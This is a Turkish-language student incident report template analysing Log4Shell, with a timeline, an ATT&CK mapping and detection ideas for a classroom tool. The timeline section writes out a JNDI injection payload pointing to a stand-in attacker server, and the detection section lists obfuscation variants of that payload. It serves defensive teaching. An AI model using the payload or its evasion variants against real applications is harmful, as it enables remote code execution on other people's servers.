# Ek A · Olay Analiz Raporu — Log4Shell (CVE-2021-44228)

> Gün 1 teslimi. En fazla 3 sayfa. Aşağıdaki **[...]** alanlarını kendi
> bilgilerinle doldur.

## 1. Künye

| Alan | Değer |
|------|-------|
| Ad soyad ve öğrenci numarası | **[...]** |
| Seçilen olay, tarih, etkilenen kurum | Log4Shell, Aralık 2021, dünya genelinde milyonlarca sistem (Apache Log4j 2 kullanan tüm uygulamalar) |
| İlgili CVE / zafiyet | **CVE-2021-44228** — Apache Log4j 2 JNDI lookup uzaktan kod çalıştırma (RCE), CVSS 10.0 |

## 2. Olay Zaman Çizelgesi

**İlk erişim nasıl sağlandı?**
Saldırgan, hedef uygulamanın **loglayacağı herhangi bir girdiye** (HTTP başlığı —
tipik olarak `User-Agent` veya `X-Api-Version` —, URL parametresi, form alanı)
`${jndi:ldap://saldirgan-sunucu/Exploit}` biçiminde bir ifade yerleştirir. Tek
bir HTTP isteği yeterlidir; kimlik doğrulama gerekmez.

**Saldırgan sistemde neler yaptı?**
1. Zafiyetli Log4j, loglanan metindeki `${jndi:...}` ifadesini **çözümler**
   (JNDI lookup).
2. Uygulama, saldırganın kontrolündeki **LDAP/RMI sunucusuna giden bağlantı**
   kurar (callback).
3. LDAP sunucusu, uzak bir sınıf dosyasına (Java class) yönlendirir; uygulama
   bu sınıfı indirip çalıştırır → **uzaktan kod çalıştırma (RCE)**.
4. RCE sonrası: komut çalıştırma, kripto madenci kurma, kalıcılık, yanal hareket,
   veri sızdırma vb.

**Olay nasıl ve ne zaman fark edildi?**
Zafiyet 9 Aralık 2021'de kamuya açıldıktan sonra, savunma ekipleri erişim
loglarında kitlesel `${jndi:...}` desenleri ve uygulama sunucularından çıkan
beklenmeyen LDAP/RMI bağlantılarıyla fark etti. İnternet ölçeğinde tarama
saniyeler içinde başladı.

## 3. ATT&CK Haritası

| Taktik | Teknik (ID) | Bu olaydaki karşılığı |
|--------|-------------|------------------------|
| Initial Access | **T1190** — Exploit Public-Facing Application | `${jndi:...}` içeren HTTP isteği internete açık uygulamayı sömürür |
| Execution | **T1059** — Command and Scripting Interpreter | İndirilen Java sınıfı sunucuda komut çalıştırır |
| Command & Control | **T1105** — Ingress Tool Transfer | Payload, LDAP yönlendirmesiyle uzak HTTP/RMI'den indirilir |
| Exfiltration / Impact | **T1041** — Exfiltration Over C2 Channel | Elde edilen veri saldırgan kanalına aktarılır (senaryo) |

## 4. Tespit Fırsatları

**Saldırgan hangi izleri bıraktı?**
- **Log:** HTTP başlık/parametrelerinde `${jndi:...}` kalıbı ve gizlenmiş
  (`${lower:}`, `${::-}`, URL-encode) varyantları.
- **Ağ:** Uygulama sunucusundan **dışarıya LDAP (389/1389), RMI (1099), DNS**
  bağlantıları — normalde bir web uygulaması bunu yapmaz.
- **Süreç:** Web sunucusu sürecinin (java) beklenmeyen alt süreç/komut
  başlatması.

**Aracımız hangi izi hedefleyecek ve neden?**
İki katman:
1. **HTTP imzası + gizleme çözme** (`jndi_signature`, `jndi_obfuscation`):
   Saldırıyı **ilk istekte**, henüz RCE gerçekleşmeden yakalar → en erken durdurma
   noktası (rubrikte "erken tespit" = yüksek puan).
2. **Giden LDAP/RMI davranışı** (`outbound_ldap_rmi`): Saldırgan HTTP imzasını
   gizleyerek atlatsa bile **callback davranışı değişmez**; bu yüzden dayanıklı
   bir ikinci savunma hattıdır.
3. **Eşik/tarama** (`jndi_burst`): Kitlesel tarama botlarını tekil imzadan ayırır.

> **Temel soru:** "Ben o gün orada olsaydım saldırıyı hangi adımda durdururdum?"
> → **1. adımda** (ilk `${jndi:...}` isteği), uygulama callback yapmadan.
